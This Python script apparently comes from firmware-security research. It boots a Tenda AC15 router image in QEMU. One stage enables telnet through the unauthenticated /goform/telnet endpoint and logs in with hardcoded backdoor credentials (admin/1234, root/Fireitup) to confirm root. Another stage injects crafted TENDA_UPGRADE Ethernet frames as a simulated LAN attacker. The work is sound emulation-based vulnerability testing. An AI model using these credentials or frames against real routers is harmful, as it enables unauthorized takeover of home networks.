#!/usr/bin/env python3
"""Boot the Tenda AC15 (B13-30) rootfs in the IotAgentQemu live harness and run staged checks.
usage: vm_run.py <rootfs> <outdir> <stage> <work_dir>
Run with cwd = a short directory (QEMU unix socket path limit).
stage 'inject2' adds a second NIC wired to a host TCP socket (-netdev socket) so raw Ethernet
frames can be injected into the guest from the host ("attacker on the LAN segment")."""
import json, socket, struct, sys, time
sys.path.insert(0, "/home/tangzhizhuo/IotAgentQemu")
from pathlib import Path
from experiments.mvp_guardrailed_harness.run_dcal37_emulation_benchmark import (
    build_adapter_from_profile, discover_companion_init_daemons,
)
from experiments.mvp_guardrailed_harness.resource_closure import discover_firmware_profile
from experiments.mvp_guardrailed_harness.contracts import BootProfileSpec, KvOrigin, KvProvenanceEntry
import experiments.mvp_guardrailed_harness.family_live_backend as flb
from experiments.mvp_guardrailed_harness.family_live_backend import FamilyLiveRuntime
from experiments.mvp_guardrailed_harness.env_paths import resolve_arm_virt_kernel

INJ_PORT = 47311


def raw_http(port, method, path, headers=None, body=None, timeout=15.0):
    hdrs = {"Host": "192.168.0.1", "Connection": "close"}
    if headers:
        hdrs.update(headers)
    req = f"{method} {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items()) + "\r\n"
    data = req.encode() + (body.encode() if isinstance(body, str) else (body or b""))
    s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    s.sendall(data)
    chunks = []
    while True:
        try:
            b = s.recv(65536)
        except socket.timeout:
            break
        if not b:
            break
        chunks.append(b)
    s.close()
    return b"".join(chunks)


def tenda_frame(ethertype, cmdtype, flag=1):
    f = bytearray(1116)
    f[0:6] = b"\xff" * 6
    f[6:12] = bytes.fromhex("021122334455")
    f[12:14] = ethertype.to_bytes(2, "big")
    f[14:28] = b"TENDA_UPGRADE\x00"
    f[46:48] = (0).to_bytes(2, "big")
    f[48:50] = cmdtype.to_bytes(2, "big")
    f[52:54] = flag.to_bytes(2, "big")
    return bytes(f)


def main():
    rootfs = Path(sys.argv[1]).resolve()
    outdir = Path(sys.argv[2])
    stage = sys.argv[3]
    log = {"stage": stage, "rootfs": str(rootfs), "events": []}

    def ev(kind, name, data):
        log["events"].append({"t": round(time.time() - t0, 2), "kind": kind, "name": name, "data": data})
        print(f"[{time.time()-t0:7.2f}] {kind} {name}: {data if isinstance(data, str) else json.dumps(data, ensure_ascii=False)[:3000]}", flush=True)

    def guest(cmd, timeout=45.0):
        assert len(cmd.encode()) < 180, len(cmd)
        rc, out = rt._run_guest(cmd, timeout=timeout)
        ev("guest", cmd, {"rc": rc, "out": out})
        return rc, out

    def http(name, method, path, headers=None, body=None):
        try:
            resp = raw_http(log["host_port"], method, path, headers, body)
            ev("http", name, {"req": f"{method} {path} {headers or ''}", "resp": resp.decode("latin1", "replace")[:1500], "bytes": len(resp)})
            return resp
        except Exception as e:
            ev("http", name, {"req": f"{method} {path}", "error": f"{type(e).__name__}: {e}"})
            return b""

    def interactive(name, cmd, steps, total_timeout=45.0):
        """Run cmd on the serial console and answer prompts: steps = [(expect_text, send_text), ...]."""
        s = rt.vm.serial
        rt.vm.drain_serial()
        out, sent, last = "", 0, time.time()
        s.sendall((cmd + "\n").encode())
        deadline = time.time() + total_timeout
        while time.time() < deadline:
            try:
                s.settimeout(0.3)
                chunk = s.recv(65536)
                if chunk:
                    out += chunk.decode("latin1")
                    last = time.time()
            except socket.timeout:
                pass
            if sent < len(steps) and steps[sent][0] in out:
                time.sleep(0.4)
                s.sendall(steps[sent][1].encode())
                out += f"\n<<< sent {steps[sent][1]!r} >>>\n"
                sent += 1
                last = time.time()
            if sent == len(steps) and time.time() - last > 3.0:
                break
        ev("interactive", name, {"cmd": cmd, "steps": steps, "sent": sent, "out": out})
        return out

    def recvn(s, n):
        buf = b""
        while len(buf) < n:
            c = s.recv(n - len(buf))
            if not c:
                raise ConnectionError("injection socket closed")
            buf += c
        return buf

    def inj_listen(s, window):
        frames, deadline = [], time.time() + window
        while time.time() < deadline:
            s.settimeout(max(0.05, deadline - time.time()))
            try:
                n = struct.unpack(">I", recvn(s, 4))[0]
                data = recvn(s, n)
            except (socket.timeout, TimeoutError):
                break
            frames.append({"len": n, "head_hex": data[:64].hex(), "ascii@14": "".join(chr(c) if 0x20 <= c < 0x7f else "." for c in data[14:64]),
                           "ethertype": data[12:14].hex() if n >= 14 else "", "type": data[48:50].hex() if n >= 50 else ""})
        return frames

    def inject(s, ethertype, cmdtype, window=2.5):
        fr = tenda_frame(ethertype, cmdtype)
        s.sendall(struct.pack(">I", len(fr)) + fr)
        got = inj_listen(s, window)
        ev("inject", f"ethertype=0x{ethertype:04x} type={cmdtype}", {"tx_len": len(fr), "rx_frames": got})
        return got

    t0 = time.time()
    profile = discover_firmware_profile(rootfs, firmware_id=rootfs.name)
    log["profile"] = {"arch": profile.arch, "libc": list(profile.libc), "bus_mode": profile.bus_mode,
                      "web_daemon": profile.web_daemon, "web_daemon_cmd": profile.web_daemon_cmd,
                      "supported": profile.supported_by_substrate}
    adapter, factory_kv = build_adapter_from_profile(profile, rootfs)
    provenance = {k: KvProvenanceEntry(key=k, value=v, origin=KvOrigin.FACTORY) for k, v in factory_kv.items()}
    spec = BootProfileSpec(
        firmware_id=adapter.family_id, arch=adapter.arch, rootfs_path=str(rootfs),
        builtin_shim_ids=list(adapter.default_builtin_shims), factory_kv=factory_kv,
        synth_kv={}, var_overlays={}, init_daemons=discover_companion_init_daemons(profile, rootfs),
        timeout_s=150.0,
    )
    kernel = resolve_arm_virt_kernel()
    if stage == "inject2":
        orig_make = flb.make_substrate

        def make_substrate(*a, **k):
            vm = orig_make(*a, **k)
            orig_cmd = vm._qemu_command

            def cmd():
                return orig_cmd() + ["-netdev", f"socket,id=n1,listen=127.0.0.1:{INJ_PORT}",
                                      "-device", "virtio-net-device,netdev=n1"]
            vm._qemu_command = cmd
            return vm
        flb.make_substrate = make_substrate
    rt = FamilyLiveRuntime(adapter, rootfs, kernel_path=kernel, work_dir=Path(sys.argv[4]),
                           boot_timeout_s=150.0, readiness_wait_s=15.0,
                           enable_resource_closure=True, max_closure_rounds=2)
    try:
        info = rt.boot(spec, provenance)
        log["boot"] = {k: (str(v) if not isinstance(v, (int, float, str, bool, type(None), dict, list)) else v) for k, v in info.items()}
        log["host_port"] = info.get("host_port")
        ev("boot", "info", {"outcome": info.get("boot_outcome"), "boot_s": info.get("boot_s"), "host_port": info.get("host_port"), "readiness": info.get("readiness")})
        guest("uname -a; ps | grep -v -E '^ *[0-9]+ 0 ' ; netstat -ltn 2>/dev/null")
        if stage == "login2":
            http("root", "GET", "/")
            guest("cp -a /webroot_ro/. /var/webroot/ 2>&1; cp -a /etc_ro/. /var/etc/ 2>&1; ls /etc | grep -c -E 'passwd|shadow'")
            guest("mount -o remount,rw,bind /dev 2>&1; mkdir -p /dev/pts; mount -t devpts devpts /dev/pts 2>&1; ls -d /dev/pts")
            http("protected_main", "GET", "/main.html")
            http("protected_upgrade", "GET", "/system_upgrade.html")
            http("telnet_get", "GET", "/goform/telnet")
            guest("sleep 2; ps | grep -E 'telnetd'; netstat -ltn 2>/dev/null | grep -E ':23 '")
            interactive("telnet_admin", "/usr/bin/telnet 127.0.0.1",
                        [("login:", "admin\r\n"), ("Password:", "1234\r\n"), ("# ", "grep -i uid /proc/self/status\r\n"), ("Uid:", "exit\r\n")])
            guest("ps | grep telnetd; netstat -ltn 2>/dev/null | grep ':23 '")
            http("telnet_get_2", "GET", "/goform/telnet")
            guest("sleep 2; ps | grep -E 'telnetd'")
            interactive("telnet_root", "/usr/bin/telnet 127.0.0.1",
                        [("login:", "root\r\n"), ("Password:", "Fireitup\r\n"), ("# ", "grep -i uid /proc/self/status\r\n"), ("Uid:", "exit\r\n")])
            guest("ps | grep telnetd; netstat -ltn 2>/dev/null | grep ':23 '")
        if stage == "inject2":
            guest("ifconfig -a 2>/dev/null | grep -E '^(br0|eth1|lo) '; cat /proc/net/packet")
            inj = socket.create_connection(("127.0.0.1", INJ_PORT), timeout=10)
            ev("inject", "connected", {"port": INJ_PORT, "idle_frames": inj_listen(inj, 0.5)})
            guest("/bin/tendaupload & sleep 1; ps | grep tendaupload; cat /proc/net/packet")
            inject(inj, 0x5151, 1)
            inject(inj, 0x5252, 4)
            rc, out = guest("sleep 1; echo MARK; ps | grep tendaupload; ls -l /var/image 2>&1")
            if "CONGRATULATIONS" not in out:
                inject(inj, 0x5151, 4)
                guest("sleep 1; echo MARK2; ps | grep tendaupload; ls -l /var/image 2>&1")
            guest("cat /proc/net/packet")
            inj.close()
    finally:
        try:
            rt.close()
            ev("close", "runtime", "closed")
        except Exception as e:
            ev("close", "runtime", f"error {e}")
    outdir.mkdir(parents=True, exist_ok=True)
    (outdir / f"vm_{stage}.json").write_text(json.dumps(log, ensure_ascii=False, indent=1))
    print("WROTE", outdir / f"vm_{stage}.json")


if __name__ == "__main__":
    main()
